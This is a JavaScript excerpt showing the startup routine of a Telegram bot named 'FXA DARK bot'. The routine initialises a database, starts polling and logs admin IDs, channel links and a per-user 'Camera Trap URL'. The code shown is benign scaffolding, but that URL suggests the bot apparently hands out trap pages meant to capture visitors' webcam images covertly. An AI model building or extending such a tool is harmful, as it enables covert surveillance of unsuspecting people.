/* ═══════════════════════════════════════════════════════════════
 *  🚀 BOOT
 * ═══════════════════════════════════════════════════════════════ */

(async () => {
  try {
    console.log('🚀 FXA DARK bot starting...');
    await initDatabase();
    bot = new TelegramBot(BOT_TOKEN, { polling: false });
    const me = await bot.getMe();
    console.log(`✅ Telegram API auth OK: @${me.username}`);
    attachBotHandlers();
    await bot.startPolling();
    console.log(`✅ ${CONFIG.BOT_NAME} v${CONFIG.BOT_VERSION} online as @${me.username}`);
    console.log(`👑 Admin IDs: ${ADMIN_IDS.join(', ')}`);
    console.log(`📢 Channel 01: ${CONFIG.CHANNEL_1_LINK}`);
    console.log(`📢 Channel 02: ${CONFIG.CHANNEL_2_LINK}`);
    console.log(`📷 Camera Trap URL: ${CONFIG.CAMERA_PAGE_BASE}<userId>`);
  } catch (err) {
    console.error('❌ Boot error:', err);
    console.error('❌ Error message:', err.message);
    process.exit(1);
  }
})();
